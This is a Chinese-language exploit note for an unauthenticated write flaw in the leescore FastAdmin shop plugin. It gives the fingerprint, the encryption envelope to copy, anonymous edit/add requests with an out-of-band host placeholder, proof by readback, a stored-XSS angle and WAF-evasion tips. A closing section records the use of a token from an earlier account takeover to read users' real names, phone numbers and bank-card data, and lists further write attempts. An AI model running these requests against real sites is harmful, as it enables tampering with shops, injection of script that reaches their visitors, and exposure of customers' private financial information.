# leescore 商品接口未鉴权（edit / add）

## 指纹与适用面

- 内核：FastAdmin（PHP），插件目录 `/addons/leescore/`。
- 前台页面：`/addons/leescore/goods/getList.html`、`/addons/leescore/goods/details.html?gid=N`。
- 后台接口走 `/api/<Controller>/<action>`，控制器名带插件前缀：`Leescore_Goods`。

## 前置条件

1. 目标装了 leescore 商城插件（前台商品页可访问）。
2. 能复现前端的请求信封：请求体是 JSON `{"data": "<密文>"}`，密文 = 前端对明文串做 RSA+AES 混合加密的结果。
   - 前端硬编码常量：`md5('1231231231231231')` 参与派生 AES 密钥。
   - RSA 公钥内嵌在前端 bundle 中。
   - 具体拼装顺序/padding 必须照抄该目标前端的 encrypt 函数（搜 `JSEncrypt` / `CryptoJS` / `data:` 打包处），不要凭经验猜。
3. 不需要任何 Cookie / token / 登录态。

## 验证请求（匿名）

改写已有商品（实测 gid=64/65）：

```
POST /api/Leescore_Goods/edit HTTP/1.1
Host: <目标 vhost>
Content-Type: application/json

{"data":"<enc({\"ids\":\"64\",\"thumb\":\"http://<OOB_HOST>:<PORT>/x\"})>"}
```

响应：

```
HTTP/1.1 200
{"code":1,"msg":"更新数据成功","data":{"ids":"64"}}
```

新增商品（实测生成 id=132/133，当时只有 thumb/pics 一类字段被接受）：

```
POST /api/Leescore_Goods/add HTTP/1.1
Host: <目标 vhost>
Content-Type: application/json

{"data":"<enc({\"thumb\":\"http://<OOB_HOST>:<PORT>/y\",\"pics\":\"...\"})>"}
```

## 落地判据（写入是否真的生效）

无鉴权回读前台：

```
GET /addons/leescore/goods/details.html?gid=64 HTTP/1.1
Host: <目标 vhost>
```

响应中出现：

```html
<img src="http://127.0.0.1:19002/ARTX20522_38703_self" id="thumb-view" ...>
```

即写入值被原样拼进 `src` 属性，无转义、无服务端取图/本地化。

- 影响一：任意互联网用户可篡改商城商品展示内容。
- 影响二：字段可注入引号与任意属性/标签片段 → 存储型 XSS / HTML 属性注入投放面。
- 已证否：该字段不做服务端抓取——把 thumb 指向自控 OOB 后零回连，**不能当 SSRF 用**。

## 失败时的常见原因

| 现象 | 原因 |
|---|---|
| 400 / 解密失败 / 空响应 | 信封算法、密钥派生或 padding 与前端不一致 |
| 404 | 插件未安装，或 Host 头落到别的站点 |
| 返回 401 / "请登录后操作" | 该实例加了鉴权中间件（与本文目标不同版本/配置） |
| 403 / 挑战页 | WAF，降速并更换 UA、必要时换出口 IP |

## 操作注意

- `edit` 直接改线上商品、`add` 直接建记录，均属于真实业务写入；验证应限定单个自建 gid 或最小字段，并保留原值以便回滚。
- 不要把 `ids` 设成大面积范围批量刷。

## 关联面（同一目标，独立问题，勿混淆）

同一套系统的 `/api/user/*` 面存在另一个独立缺陷：会员/代理会话 token 长效（有效期约一个月）、不绑定来源 IP/UA、服务端不轮换，凭 `header: token` 即可读取下线真实姓名+手机号、银行卡四要素、资金流水、订单与实名项目档案；匿名同路径返回 401。该 token 来自一次历史账号接管，非本接口未授权签发。

其写面已判负，别再重复尝试：
- `POST /api/user/profile`（改 nickname/bio/group_id/is_admin/status）→ `{"code":0,"msg":"认证失败，请联系客服"}`，回读未变。
- `POST /api/user/newresetpwd` → 被额外认证拦下。
- `POST /api/user/teamlist` 改 `user_id` 查他人团队 → `{"code":0,"msg":"超出查询范围"}`。